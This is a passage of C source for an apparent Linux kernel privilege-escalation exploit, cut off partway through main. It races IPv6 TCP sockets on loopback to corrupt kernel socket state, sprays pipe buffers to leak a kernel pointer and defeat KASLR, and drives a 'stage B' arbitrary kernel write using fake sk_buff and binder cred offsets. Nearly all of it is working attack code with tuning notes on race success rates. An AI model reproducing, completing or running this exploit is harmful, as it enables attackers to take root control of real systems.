    addr.sin6_port = htons(port);
    addr.sin6_addr = in6addr_any;
    if (bind(fd, (struct sockaddr *)&addr, sizeof(addr)) != 0 ||
        listen(fd, 16) != 0)
        goto fail;
    if (attach_filter(fd, filter) != 0)
        goto fail;
    if (getsockname(fd, (struct sockaddr *)out, &len) != 0)
        goto fail;
    out->sin6_addr = in6addr_loopback;
    return fd;
fail: {
        int e = errno;

        close(fd);
        return -e;
    }
}

static int make_q(uint16_t port, struct sockaddr_in6 *out)
{
    socklen_t len = sizeof(*out);
    int fd, one = 1, tmo = RETAIN_TIMEOUT_MS;

    fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
    if (fd < 0)
        return -errno;
    if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) != 0 ||
        setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) != 0 ||
        setsockopt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, &tmo, sizeof(tmo)) !=
            0)
        goto fail;
    memset(out, 0, sizeof(*out));
    out->sin6_family = AF_INET6;
    out->sin6_port = htons(port);
    out->sin6_addr = in6addr_loopback;
    if (bind(fd, (struct sockaddr *)out, sizeof(*out)) != 0 ||
        getsockname(fd, (struct sockaddr *)out, &len) != 0)
        goto fail;
    return fd;
fail: {
        int e = errno;

        close(fd);
        return -e;
    }
}

static void *old_thread(void *opaque)
{
    struct old_arg *a = opaque;
    struct sockaddr_in6 addr;
    int err;

    err = pin_cpu(a->cpu);
    if (err)
        goto fail;
    memset(&addr, 0, sizeof(addr));
    addr.sin6_family = AF_INET6;
    addr.sin6_addr = in6addr_loopback;
    addr.sin6_port = htons(a->port);
    a->fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
    if (a->fd < 0) {
        err = errno;
        goto fail;
    }
    err = set_int_opt(a->fd, IPPROTO_TCP, TCP_NODELAY, 1);
    if (err)
        goto fail;
    err = connect_wait(a->fd, (struct sockaddr *)&addr, sizeof(addr),
                       after_ms(CONNECT_TIMEOUT_MS));
    if (err)
        goto fail;
    atomic_store_explicit(&a->ready, 1, memory_order_release);
    while (atomic_load_explicit(&a->go, memory_order_acquire) == 0) {
        if (atomic_load_explicit(&a->cancel, memory_order_relaxed) != 0 ||
            stopping()) {
            err = ECANCELED;
            goto fail;
        }
        relax_cpu();
    }
    if (atomic_load_explicit(&a->cancel, memory_order_acquire) != 0) {
        err = ECANCELED;
        goto fail;
    }
    atomic_store_explicit(&a->armed, 1, memory_order_release);
    err = send_exact_once(a->fd, "P", 1);
    if (err)
        atomic_store_explicit(&a->error, err, memory_order_release);
    atomic_store_explicit(&a->done, 1, memory_order_release);
    return NULL;

fail:
    atomic_store_explicit(&a->error, err ? err : EIO, memory_order_release);
    atomic_store_explicit(&a->ready, 1, memory_order_release);
    atomic_store_explicit(&a->armed, 1, memory_order_release);
    atomic_store_explicit(&a->done, 1, memory_order_release);
    return NULL;
}

static void lane_sample_v(struct lane *l, ssize_t sent, bool early)
{
    (void)early;
    if (sent != (ssize_t)OOO_LEN)
        return;
    l->v_done = true;
    l->l_before_v = l->l_done;
    l->peer_inflight_at_v =
        atomic_load_explicit(&l->old->done, memory_order_acquire) == 0;
    l->peer_inflight_sampled = true;
}

static int lane_connect_finish(int fd, const struct sockaddr *addr,
                               socklen_t alen, uint64_t deadline)
{
    unsigned int quick = 0;

    for (;;) {
        int rc = connect(fd, addr, alen);

        if (rc == 0 || (rc < 0 && errno == EISCONN))
            return 0;
        if (rc < 0 && errno != EINPROGRESS && errno != EALREADY &&
            errno != EINTR)
            return errno;
        if (g_interrupted || now_ns() >= deadline)
            return ETIMEDOUT;
        if (++quick >= 128U)
            break;
        relax_cpu();
    }
    for (;;) {
        struct pollfd pfd = { .fd = fd, .events = POLLOUT };
        uint64_t now = now_ns();
        int timeout, rc, soerr = 0;
        socklen_t slen = sizeof(soerr);

        if (g_interrupted || now >= deadline)
            return ETIMEDOUT;
        timeout = (int)((deadline - now + 999999) / 1000000);
        if (timeout < 1)
            timeout = 1;
        rc = poll(&pfd, 1, timeout);
        if (rc < 0) {
            if (errno == EINTR)
                continue;
            return errno;
        }
        if (rc == 0)
            return ETIMEDOUT;
        if (getsockopt(fd, SOL_SOCKET, SO_ERROR, &soerr, &slen) != 0)
            return errno;
        return soerr;
    }
}

static void *lane_thread(void *opaque)
{
    struct lane *l = opaque;
    unsigned char lost[LOST_LEN];
    unsigned char vdata[OOO_LEN];
    int rc;

    l->final_error = pin_cpu(l->cpu);
    if (l->final_error)
        goto out;
    memset(lost, 'L', sizeof(lost));
    memset(vdata, 'V', sizeof(vdata));
    atomic_store_explicit(&l->ready, 1, memory_order_release);
    while (atomic_load_explicit(&l->go, memory_order_acquire) == 0) {
        if (atomic_load_explicit(&l->cancel, memory_order_relaxed) != 0 ||
            stopping()) {
            l->final_error = ECANCELED;
            goto out;
        }
        relax_cpu();
    }
    if (atomic_load_explicit(&l->cancel, memory_order_acquire) != 0) {
        l->final_error = ECANCELED;
        goto out;
    }
    while (!stopping() && now_ns() < l->start_ns)
        relax_cpu();
    rc = connect(l->fd, (const struct sockaddr *)&l->dest,
                 sizeof(l->dest));
    l->first_connect_errno = rc == 0 ? 0 : errno;
    if (rc != 0 && errno != EINPROGRESS && errno != EALREADY &&
        errno != EINTR && errno != EISCONN) {
        l->final_error = errno;
        goto out;
    }
    if (l->sender) {
        ssize_t n = send(l->fd, lost, sizeof(lost),
                         MSG_DONTWAIT | MSG_NOSIGNAL);

        l->l_done = n == (ssize_t)sizeof(lost);
        lane_sample_v(l,
                      send(l->fd, vdata, sizeof(vdata),
                           MSG_DONTWAIT | MSG_NOSIGNAL),
                      true);
    }
    l->final_error = lane_connect_finish(
        l->fd, (const struct sockaddr *)&l->dest, sizeof(l->dest),
        l->deadline_ns);
    if (l->final_error)
        goto out;
    if (l->sender && !l->l_done) {
        ssize_t n = send(l->fd, lost, sizeof(lost),
                         MSG_DONTWAIT | MSG_NOSIGNAL);

        l->l_done = n == (ssize_t)sizeof(lost);
    }
    if (l->sender && l->l_done && !l->v_done)
        lane_sample_v(l,
                      send(l->fd, vdata, sizeof(vdata),
                           MSG_DONTWAIT | MSG_NOSIGNAL),
                      false);
    if (l->sender && (!l->l_done || !l->v_done))
        l->final_error = errno ? errno : EIO;
out:
    atomic_store_explicit(&l->ready, 1, memory_order_release);
    atomic_store_explicit(&l->done, 1, memory_order_release);
    return NULL;
}

/* 9.683（ExtractKit）: 门禁取证。384 组静默失败时无法判断卡在哪一道门，这里每组
 * 失败打一行原因码：前 GATE_LOG_HEAD 组全打，之后每 32 组打一次。只写 stderr，
 * 不参与任何判定。 */
static unsigned int g_gate_misses, g_gate_usable;
static unsigned int g_leak_tries, g_leak_err, g_leak_nohazard;
#define GATE_LOG_HEAD 8U
static void gate_log(unsigned int attempt, int err, bool morphed,
                     bool candidate_gate, bool usable_gate, bool root_gate,
                     bool connected, unsigned int ooo, unsigned int ooo_after,
                     unsigned int rmem, unsigned int backlog, int post_err,
                     int mem_err, bool v_done, bool infl_sampled,
                     bool infl_at_v, bool l_before_v)
{
    unsigned int n = g_gate_misses++;

    if (usable_gate)
        g_gate_usable++;

    if (n >= GATE_LOG_HEAD && (n & 31U) != 0)
        return;
    fprintf(stderr,
            "[!] gate a=%u err=%d morph=%d cand=%d usable=%d root=%d conn=%d "
            "ooo=%u/%u rmem=%u bl=%u post_err=%d mem_err=%d vdone=%d "
            "infl=%d/%d lbv=%d miss=%u\n",
            attempt, err, morphed ? 1 : 0, candidate_gate ? 1 : 0,
            usable_gate ? 1 : 0, root_gate ? 1 : 0, connected ? 1 : 0, ooo,
            ooo_after, rmem, backlog, post_err, mem_err, v_done ? 1 : 0,
            infl_sampled ? 1 : 0, infl_at_v ? 1 : 0, l_before_v ? 1 : 0, n);
}

static int run_race(const struct race_cfg *cfg, const struct sock_filter *filter,
                    int old_cpu, int morph_cpu, int v_cpu, int q_cpu,
                    struct race_result *res)
{
    unsigned int attempt;

    memset(res, 0, sizeof(*res));
    res->victim_fd = -1;
    res->q_fd = -1;
    res->old_fd = -1;
    for (attempt = 1; attempt <= cfg->attempts && !stopping(); attempt++) {
        struct sockaddr_in6 vaddr, qaddr;
        struct sockaddr unspec;
        struct old_arg old;
        struct lane vl, ql;
        pthread_t old_tid, v_tid, q_tid;
        uint64_t start, deadline;
        unsigned int ooo = 0, ooo_after = 0;
        unsigned int rmem = UINT_MAX, backlog = UINT_MAX;
        int victim_fd = -1, q_fd = -1;
        int err = 0, post_err = 0, mem_err = 0;
        int t_err;
        bool old_started = false, v_started = false, q_started = false;
        bool v_joined = false, q_joined = false, old_joined = false;
        bool morphed = false, lanes_done = false;
        bool candidate_gate = false, usable_gate = false;
        bool root_gate = false, connected = false;
        uint16_t vport = (uint16_t)(BASE_PORT + cfg->port_offset +
                                    attempt - 1U);
        uint16_t qport = (uint16_t)(BASE_PORT + PORT_GAP +
                                    cfg->port_offset + attempt - 1U);

        memset(&vl, 0, sizeof(vl));
        memset(&ql, 0, sizeof(ql));
        memset(&unspec, 0, sizeof(unspec));
        unspec.sa_family = AF_UNSPEC;
        if (pin_cpu(morph_cpu) != 0)
            return EINVAL;
        victim_fd = make_victim(filter, vport, &vaddr);
        if (victim_fd < 0) {
            err = -victim_fd;
            victim_fd = -1;
            goto round_done;
        }
        q_fd = make_q(qport, &qaddr);
        if (q_fd < 0) {
            err = -q_fd;
            q_fd = -1;
            goto round_done;
        }
        memset(&old, 0, sizeof(old));
        old.port = ntohs(vaddr.sin6_port);
        old.cpu = old_cpu;
        old.fd = -1;
        atomic_init(&old.ready, 0);
        atomic_init(&old.go, 0);
        atomic_init(&old.cancel, 0);
        atomic_init(&old.armed, 0);
        atomic_init(&old.done, 0);
        atomic_init(&old.error, 0);
        atomic_init(&vl.ready, 0);
        atomic_init(&vl.go, 0);
        atomic_init(&vl.cancel, 0);
        atomic_init(&vl.done, 0);
        atomic_init(&ql.ready, 0);
        atomic_init(&ql.go, 0);
        atomic_init(&ql.cancel, 0);
        atomic_init(&ql.done, 0);
        vl.fd = victim_fd;
        vl.cpu = v_cpu;
        vl.sender = false;
        vl.dest = qaddr;
        vl.old = &old;
        ql.fd = q_fd;
        ql.cpu = q_cpu;
        ql.sender = true;
        ql.dest = vaddr;
        ql.old = &old;

        t_err = pthread_create(&v_tid, NULL, lane_thread, &vl);
        if (t_err) {
            err = t_err;
            goto round_done;
        }
        v_started = true;
        t_err = pthread_create(&q_tid, NULL, lane_thread, &ql);
        if (t_err) {
            err = t_err;
            goto round_done;
        }
        q_started = true;
        {
            uint64_t dl = after_ms(BARRIER_TIMEOUT_MS);

            while (!(atomic_load_explicit(&vl.ready, memory_order_acquire) &&
                     atomic_load_explicit(&ql.ready, memory_order_acquire))) {
                if (g_interrupted || now_ns() >= dl) {
                    err = ETIMEDOUT;
                    goto round_done;
                }
                relax_cpu();
            }
        }
        t_err = pthread_create(&old_tid, NULL, old_thread, &old);
        if (t_err) {
            err = t_err;
            goto round_done;
        }
        old_started = true;
        if (!wait_word(&old.ready, after_ms(BARRIER_TIMEOUT_MS)) ||
            atomic_load_explicit(&old.error, memory_order_acquire) != 0) {
            err = atomic_load_explicit(&old.error, memory_order_acquire);
            if (!err)
                err = ETIMEDOUT;
            goto round_done;
        }
        atomic_store_explicit(&old.go, 1, memory_order_release);
        if (!wait_word(&old.armed, after_ms(BARRIER_TIMEOUT_MS))) {
            err = ETIMEDOUT;
            goto round_done;
        }
        busy_wait_us(cfg->delay_us);
        if (connect(victim_fd, &unspec, sizeof(unspec)) != 0) {
            err = errno;
            goto round_done;
        }
        morphed = true;
        start = now_ns() + cfg->lead_ns;
        deadline = after_ms(CONNECT_TIMEOUT_MS);
        vl.start_ns = start + cfg->v_lag_ns;
        ql.start_ns = start + cfg->q_lag_ns;
        vl.deadline_ns = deadline;
        ql.deadline_ns = deadline;
        atomic_store_explicit(&vl.go, 1, memory_order_release);
        atomic_store_explicit(&ql.go, 1, memory_order_release);
        {
            uint64_t dl = deadline;

            while (!(atomic_load_explicit(&vl.done, memory_order_acquire) &&
                     atomic_load_explicit(&ql.done, memory_order_acquire))) {
                if (g_interrupted || now_ns() >= dl) {
                    lanes_done = false;
                    break;
                }
                relax_cpu();
            }
            if (atomic_load_explicit(&vl.done, memory_order_acquire) &&
                atomic_load_explicit(&ql.done, memory_order_acquire))
                lanes_done = true;
        }
        if (!lanes_done) {
            atomic_store_explicit(&vl.cancel, 1, memory_order_release);
            atomic_store_explicit(&ql.cancel, 1, memory_order_release);
        }
        pthread_join(v_tid, NULL);
        v_joined = true;
        pthread_join(q_tid, NULL);
        q_joined = true;
        err = read_ooo_packets(victim_fd, &ooo);
        candidate_gate = ql.v_done && ql.peer_inflight_sampled &&
                         ql.peer_inflight_at_v && ooo != 0U;
        connected = vl.final_error == 0 && ql.final_error == 0;
        usable_gate = candidate_gate && connected && ql.l_before_v;
        if (usable_gate) {
            int shield = set_int_opt(victim_fd, IPPROTO_IPV6,
                                     IPV6_MINHOPCOUNT, 200);

            if (shield != 0) {
                fprintf(stderr, "[!] reset shield failed: %s\n",
                        strerror(shield));
            }
            if (!wait_word(&old.done, after_ms(BARRIER_TIMEOUT_MS)) ||
                atomic_load_explicit(&old.error, memory_order_acquire) !=
                    0) {
                err = EIO;
                goto round_done;
            }
            pthread_join(old_tid, NULL);
            old_joined = true;
            post_err = read_ooo_packets(victim_fd, &ooo_after);
            mem_err = read_sock_mem(victim_fd, &rmem, &backlog);
        }
        root_gate = usable_gate && post_err == 0 && ooo_after != 0U &&
                    mem_err == 0 && rmem == 0U && backlog == 0U;
        if (!root_gate)
            goto round_done;
        res->hazardous = true;
        res->victim_fd = victim_fd;
        res->q_fd = q_fd;
        res->old_fd = old.fd;
        res->attempt = attempt;
        res->victim_ooo = ooo;
        return 0;

round_done:
        gate_log(attempt, err, morphed, candidate_gate, usable_gate, root_gate,
                 connected, ooo, ooo_after, rmem, backlog, post_err, mem_err,
                 ql.v_done, ql.peer_inflight_sampled, ql.peer_inflight_at_v,
                 ql.l_before_v);
        if (v_started && !v_joined) {
            atomic_store_explicit(&vl.cancel, 1, memory_order_release);
            atomic_store_explicit(&vl.go, 1, memory_order_release);
            pthread_join(v_tid, NULL);
        }
        if (q_started && !q_joined) {
            atomic_store_explicit(&ql.cancel, 1, memory_order_release);
            atomic_store_explicit(&ql.go, 1, memory_order_release);
            pthread_join(q_tid, NULL);
        }
        if (old_started && !old_joined) {
            atomic_store_explicit(&old.cancel, 1, memory_order_release);
            atomic_store_explicit(&old.go, 1, memory_order_release);
            pthread_join(old_tid, NULL);
            old_joined = true;
        }
        if (morphed) {
            if (res->held_count >= MAX_ROUNDS) {
                fprintf(stderr, "[!] held rounds exhausted\n");
                break;
            }
            res->held[res->held_count].victim_fd = victim_fd;
            res->held[res->held_count].q_fd = q_fd;
            res->held[res->held_count].old_fd = old.fd;
            res->held_count++;
            victim_fd = -1;
            q_fd = -1;
            old.fd = -1;
            continue;
        }
        if (q_fd >= 0)
            close(q_fd);
        if (victim_fd >= 0)
            close(victim_fd);
        if (old_started && old.fd >= 0)
            close(old.fd);
    }
    return stopping() ? ETIMEDOUT : EAGAIN;
}

/* ---------------------------------------------------------- leak stage A */

struct aux_arg {
    struct tcp_pair *pair;
    int cpu;
    unsigned int b_len;
    unsigned int l_len;
    atomic_int ready, phase, b_done, release, error;
};

struct leak_stage {
    struct tcp_pair aux;
    struct aux_arg arg;
    pthread_t aux_tid;
    int (*pipes)[2];
    unsigned int pipes_made;
    bool aux_started, aux_joined;
    struct race_result race;
};

/* The peeked bytes start at page offset LEAK_LOST_SIZE (the L payload).
 * The pipe ring array reused the page from offset 0; the slot filled by
 * PIPE_FILL_LEN is slot 2, whose ops pointer sits at
 * 2 * pipe_buffer_size + pipe_buffer_ops_off. */
static int full_scan_leak_payload(int fd, uint64_t *candidate)
{
    unsigned char data[OOO_LEN];
    unsigned long off;
    uint64_t word;
    ssize_t n;

    memset(data, 0, sizeof(data));
    n = recv(fd, data, sizeof(data), MSG_PEEK | MSG_DONTWAIT);
    if (n < 0)
        return errno;
    off = 2UL * g_prof.pipe_buffer_size + g_prof.pipe_buffer_ops_off;
    if (off < LEAK_LOST_SIZE || ((off - LEAK_LOST_SIZE) & 7UL) != 0)
        return ENODATA;
    off -= LEAK_LOST_SIZE;
    if (n < (ssize_t)(off + sizeof(word)))
        return ENODATA;
    memcpy(&word, data + off, sizeof(word));
    *candidate = word;
    return 0;
}

static bool validate_slide(uint64_t leaked_ops, uint64_t *slide)
{
    uint64_t disp;

    if (leaked_ops < g_prof.sym_anon_pipe_buf_ops)
        return false;
    disp = leaked_ops - g_prof.sym_anon_pipe_buf_ops;
    if (disp < g_prof.slide_min || disp >= g_prof.slide_max ||
        (disp & (g_prof.slide_align - 1U)) != 0)
        return false;
    *slide = disp;
    return true;
}

static void *aux_thread(void *opaque)
{
    struct aux_arg *a = opaque;
    unsigned char lost[LEAK_LOST_SIZE];
    unsigned char behind[CRED_B_LEN];
    unsigned char byte;
    unsigned int blen = a->b_len ? a->b_len : OOO_LEN;
    unsigned int llen = a->l_len ? a->l_len : LEAK_LOST_SIZE;
    int err = 0, phase;

    err = pin_cpu(a->cpu);
    if (err)
        goto fail;
    memset(lost, 'L', sizeof(lost));
    memset(behind, 'B', blen);
    err = send_exact_once(a->pair->tx, lost, llen);
    if (err)
        goto fail;
    atomic_store_explicit(&a->ready, 1, memory_order_release);
    for (;;) {
        phase = atomic_load_explicit(&a->phase, memory_order_acquire);
        if (phase != 0)
            break;
        if (stopping()) {
            err = ETIMEDOUT;
            goto fail;
        }
        futex_wait_word(&a->phase, 0);
    }
    if (phase < 0) {
        atomic_store_explicit(&a->b_done, 1, memory_order_release);
        return NULL;
    }
    err = send_exact_once(a->pair->tx, behind, blen);
    if (err == 0)
        (void)recv(a->pair->rx, &byte, sizeof(byte),
                   MSG_PEEK | MSG_DONTWAIT);
    else
        atomic_store_explicit(&a->error, err, memory_order_release);
    atomic_store_explicit(&a->b_done, 1, memory_order_release);
    while (atomic_load_explicit(&a->release, memory_order_acquire) == 0)
        futex_wait_word(&a->release, 0);
    return NULL;

fail:
    atomic_store_explicit(&a->error, err ? err : EIO, memory_order_release);
    atomic_store_explicit(&a->ready, 1, memory_order_release);
    atomic_store_explicit(&a->b_done, 1, memory_order_release);
    return NULL;
}

static void cleanup_leak_miss(struct leak_stage *st)
{
    int rc;

    atomic_store_explicit(&st->arg.phase, -1, memory_order_release);
    futex_wake_word(&st->arg.phase);
    atomic_store_explicit(&st->arg.release, 1, memory_order_release);
    futex_wake_word(&st->arg.release);
    rc = pthread_join(st->aux_tid, NULL);
    if (rc != 0) {
        fprintf(stderr, "[!] aux join failed: %s\n", strerror(rc));
    }
    st->aux_joined = true;
    if (st->aux.tx >= 0) {
        close(st->aux.tx);
        st->aux.tx = -1;
    }
    if (st->aux.rx >= 0) {
        close(st->aux.rx);
        st->aux.rx = -1;
    }
}

static bool run_leak_stage(struct leak_stage *st, unsigned int stage_index,
                           const struct race_cfg *base, const struct sock_filter *filter,
                           int old_cpu, int morph_cpu, int v_cpu, int q_cpu,
                           uint64_t *slide_out)
{
    struct race_cfg cfg = *base;
    struct sockaddr unspec;
    struct linger abort_l = { .l_onoff = 1, .l_linger = 0 };
    uint64_t candidate = 0;
    unsigned int aux_ooo = 0, unacked = UINT_MAX, fd_budget, i;
    int err, queued = 0, t_err, result = 0;

    memset(st, 0, sizeof(*st));
    st->aux.tx = -1;
    st->aux.rx = -1;
    st->race.victim_fd = -1;
    st->race.q_fd = -1;
    st->race.old_fd = -1;
    memset(&unspec, 0, sizeof(unspec));
    unspec.sa_family = AF_UNSPEC;
    st->arg.pair = &st->aux;
    st->arg.cpu = q_cpu;
    st->arg.b_len = OOO_LEN;
    st->arg.l_len = LEAK_LOST_SIZE;
    atomic_init(&st->arg.ready, 0);
    atomic_init(&st->arg.phase, 0);
    atomic_init(&st->arg.b_done, 0);
    atomic_init(&st->arg.release, 0);
    atomic_init(&st->arg.error, 0);

    g_leak_tries++;
    cfg.attempts = 1;
    cfg.delay_us = leak_delay_us[stage_index % LEAK_MAX_STAGES];
    cfg.port_offset = (uint16_t)((stage_index & 0x3ffU) * 32U);

    err = make_aux_pair(filter, &st->aux);
    if (err) {
        g_last_aux_err = err;
        g_aux_fail++;
        fprintf(stderr, "[!] leak aux pair: %s: %s (errno=%d)\n", g_step,
                strerror(err), err);
        return false;
    }
    g_aux_fail = 0;
    t_err = pthread_create(&st->aux_tid, NULL, aux_thread, &st->arg);
    if (t_err) {
        fprintf(stderr, "[!] aux thread: %s\n", strerror(t_err));
        close(st->aux.tx);
        close(st->aux.rx);
        return false;
    }
    st->aux_started = true;
    if (!wait_word(&st->arg.ready, after_ms(BARRIER_TIMEOUT_MS)) ||
        atomic_load_explicit(&st->arg.error, memory_order_acquire) != 0) {
        fprintf(stderr, "[!] leak aux L prep failed\n");
        cleanup_leak_miss(st);
        return false;
    }
    if (ioctl(st->aux.rx, FIONREAD, &queued) != 0 || queued != 0) {
        fprintf(stderr, "[!] leak aux L filter state: queued=%d\n", queued);
        cleanup_leak_miss(st);
        return false;
    }

    err = run_race(&cfg, filter, old_cpu, morph_cpu, v_cpu, q_cpu,
                   &st->race);
    if (err) {
        if (g_leak_err < GATE_LOG_HEAD || (g_leak_err & 31U) == 0)
            fprintf(stderr, "[!] leak race err=%d a=%u\n", err, stage_index);
        g_leak_err++;
        cleanup_leak_miss(st);
        return false;
    }
    if (!st->race.hazardous) {
        if (g_leak_nohazard < GATE_LOG_HEAD || (g_leak_nohazard & 31U) == 0)
            fprintf(stderr, "[!] leak race no hazard a=%u\n", stage_index);
        g_leak_nohazard++;
        cleanup_leak_miss(st);
        return false;
    }

    err = pin_cpu(q_cpu);
    if (err)
        goto quarantine;
    if (setsockopt(st->race.q_fd, SOL_SOCKET, SO_LINGER, &abort_l,
                   sizeof(abort_l)) != 0)
        goto quarantine;
    close(st->race.q_fd);
    st->race.q_fd = -1;
    atomic_store_explicit(&st->arg.phase, 1, memory_order_release);
    futex_wake_word(&st->arg.phase);
    (void)sched_yield();
    if (!wait_word(&st->arg.b_done, after_ms(BARRIER_TIMEOUT_MS)) ||
        atomic_load_explicit(&st->arg.error, memory_order_acquire) != 0) {
        fprintf(stderr, "[!] leak B reclaim failed\n");
        goto quarantine;
    }
    if (connect(st->race.victim_fd, &unspec, sizeof(unspec)) != 0) {
        fprintf(stderr, "[!] leak stale purge failed: %s\n", strerror(errno));
        goto quarantine;
    }
    fd_budget = budget_pipes();
    if (fd_budget < PIPE_LEAK_COUNT) {
        fprintf(stderr, "[!] pipe fd budget %u\n", fd_budget);
        goto quarantine;
    }
    st->pipes = calloc(PIPE_LEAK_COUNT, sizeof(*st->pipes));
    if (!st->pipes)
        goto quarantine;
    for (i = 0; i < PIPE_LEAK_COUNT; i++) {
        st->pipes[i][0] = -1;
        st->pipes[i][1] = -1;
    }
    st->pipes_made = create_pipes(st->pipes, PIPE_LEAK_COUNT);
    if (st->pipes_made != PIPE_LEAK_COUNT) {
        fprintf(stderr, "[!] pipe precreate %u/%u\n", st->pipes_made,
                PIPE_LEAK_COUNT);
        goto quarantine;
    }
    atomic_store_explicit(&st->arg.release, 1, memory_order_release);
    futex_wake_word(&st->arg.release);
    t_err = pthread_join(st->aux_tid, NULL);
    if (t_err) {
        fprintf(stderr, "[!] aux join: %s\n", strerror(t_err));
        goto quarantine;
    }
    st->aux_joined = true;

    read_ooo_packets(st->aux.rx, &aux_ooo);
    err = detach_filter(st->aux.rx);
    if (err) {
        fprintf(stderr, "[!] leak detach filter: %s\n", strerror(err));
        goto quarantine;
    }
    err = wait_queued(st->aux.rx, (int)(LEAK_LOST_SIZE + OOO_LEN),
                      after_ms(RETRANSMIT_TIMEOUT_MS));
    if (err) {
        fprintf(stderr, "[!] leak retransmit wait: %s\n", strerror(err));
        goto quarantine;
    }
    err = set_int_opt(st->aux.rx, IPPROTO_IP, 21 /* IP_MINTTL */, 200);
    if (err) {
        fprintf(stderr, "[!] leak minttl shield: %s\n", strerror(err));
        goto quarantine;
    }
    err = consume_exact(st->aux.rx, LEAK_LOST_SIZE);
    if (err) {
        fprintf(stderr, "[!] leak consume L: %s\n", strerror(err));
        goto quarantine;
    }
    err = wait_all_acked(st->aux.tx, after_ms(BARRIER_TIMEOUT_MS),
                         &unacked);
    if (err) {
        fprintf(stderr, "[!] leak acked wait: %s\n", strerror(err));
        goto quarantine;
    }
    for (i = 0; i < st->pipes_made; i++) {
        int sz = fcntl(st->pipes[i][1], F_SETPIPE_SZ, PIPE_LEAK_SIZE);

        if (sz != PIPE_LEAK_SIZE) {
            fprintf(stderr, "[!] pipe resize %u: rc=%d errno=%d\n", i, sz,
                    errno);
            goto quarantine;
        }
    }
    if (fill_pipes(st->pipes, st->pipes_made) != st->pipes_made) {
        fprintf(stderr, "[!] pipe fill incomplete\n");
        goto quarantine;
    }
    err = full_scan_leak_payload(st->aux.rx, &candidate);
    if (err) {
        fprintf(stderr, "[-] leak stage %u: payload scan %s\n", stage_index,
                strerror(err));
        result = -1;
        goto done_pipes;
    }
    if (!validate_slide(candidate, slide_out)) {
        fprintf(stderr,
                "[-] leak stage %u: candidate %#" PRIx64 " not a slide\n",
                stage_index, candidate);
        result = -1;
        goto done_pipes;
    }
    result = 1;
    printf("[+] KASLR leak: ops=%#" PRIx64 " slide=%#" PRIx64 "\n",
           candidate, *slide_out);
    fflush(stdout);

done_pipes:
    retire_pipes(st->pipes, st->pipes_made);
    close_pipes(st->pipes, st->pipes_made);
    free(st->pipes);
    st->pipes = NULL;
    return result == 1;

quarantine:
    fprintf(stderr, "[!] leak stage %u in hazardous state; parking\n",
            stage_index);
    fflush(stderr);
    for (;;)
        pause();
}

/* ------------------------------------------------------------------ main */

#include "stageb.inc"
#include "lateload.inc"

static uint64_t read_cap_eff(void)
{
    FILE *f = fopen("/proc/self/status", "r");
    char line[256];
    uint64_t v = 0;

    if (!f)
        return 0;
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, "CapEff:", 7)) {
            (void)sscanf(line + 7, "%llx",
                         (unsigned long long *)&v);
            break;
        }
    }
    fclose(f);
    return v;
}

/* Stage B race timing pool.  Measured hazard rate (hazardous root per
 * try) over the full 960-combo sweep was ~15%; it rises to ~72% when
 * the dead knobs are dropped (delay >= 8, lead <= 30000, qlag <= 2000)
 * and vlag=2000 combos (which hazard but rarely reclaim) are excluded.
 * Fewer trials per write also keeps the run inside the clean-heap
 * window (docs: late-boot miss rate grows with cumulative trials). */
static int do_stage_b_write(uint64_t slide, uint64_t target, uint32_t delta,
                            const char *name, const struct sock_filter *filter,
                            const int cpus[RECLAIM_CPU_COUNT])
{
    static const unsigned int dly[11] = {
        8, 9, 10, 12, 14, 16, 18, 20, 24, 28, 32
    };
    static const uint64_t leads[3] = { 0, 10000, 30000 };
    static const uint64_t qlags[2] = { 0, 2000 };
    struct stage_b sb;
    unsigned int trial;

    sb_log("[*] write: %s target=%#" PRIx64 " delta=%#x\n", name, target,
           delta);
    for (trial = 0; trial < 64U && !stopping(); trial++) {
        unsigned int idx = (g_sb_timing++ * 53U) % 66U; /* stride coprime */
        unsigned int slot = 400U + ((g_sb_slot++) % 891U);
        unsigned int dv = dly[idx % 11U];
        uint64_t lv = leads[(idx / 11U) % 3U];
        uint64_t qv = qlags[(idx / 33U) % 2U];
        uint64_t vv = 0;
        int rc;

        if (trial == 0)
            prime_stage(cpus);
        sb_log("    try %u (slot=%u delay=%u lead=%" PRIu64
               " qlag=%" PRIu64 " vlag=%" PRIu64 ")\n",
               trial + 1, slot, dv, lv, qv, vv);
        rc = run_stage_b_once(&sb, slide, target, delta, filter, cpus, slot,
                              dv, lv, qv, vv);
        if (rc == 1)
            return 1;
    }
    return 0;
}

/* Chain-buffer geometry check for the loaded profile: the fake sk_buff
 * and fclone_ref must fit inside the 448-byte option buffer, the binder
 * fingerprint fields inside the 96-byte peek, and the option allocation
 * inside the kmalloc-512 slab class. */
static int profile_geometry_check(void)
{
    unsigned long fake_off, fref_off;
    long pid_off, cred_off, self_off;

    if (g_prof.txopt_size > RTHDR_OPTLEN ||
        (unsigned long)g_prof.txopt_size + RTHDR_OPTLEN > 512UL)
        return -1;
    fake_off = (unsigned long)(g_prof.fclones_skb2_off - g_prof.txopt_size);
    fref_off = (unsigned long)(g_prof.fclones_ref_off - g_prof.txopt_size);
    if (fake_off + g_prof.skb_users_off + 4 > RTHDR_OPTLEN ||
        fref_off + 4 > RTHDR_OPTLEN)
        return -1;
    pid_off = (long)g_prof.binder_pid_off - (long)CRED_L_LEN;
    cred_off = (long)g_prof.binder_cred_off - (long)CRED_L_LEN;
    self_off = (long)g_prof.binder_self_off - (long)CRED_L_LEN;
    if (pid_off < 0 || pid_off + 4 > CRED_B_LEN ||
        cred_off < 0 || cred_off + 8 > CRED_B_LEN ||
        self_off < 0 || self_off + 16 > CRED_B_LEN)
        return -1;
    return 0;
}

int main(int argc, char **argv)
{
    int old_cpu = -1, morph_cpu = -1, v_cpu = -1, q_cpu = -1;
    int cpus[RECLAIM_CPU_COUNT];
    cpu_set_t allowed;
    int cpu, count = 0;
    struct sock_filter *filter;
    struct leak_stage lst;
    uint64_t slide = 0;
    unsigned int i;
    bool leaked = false;
    const char *profile_path = NULL;
    char perr[256];

    setvbuf(stdout, NULL, _IOLBF, 0);
    setvbuf(stderr, NULL, _IOLBF, 0);
    install_signals();

    for (i = 1; i < (unsigned int)argc; i++) {
        if (!strcmp(argv[i], "--profile") && (int)i + 1 < argc)
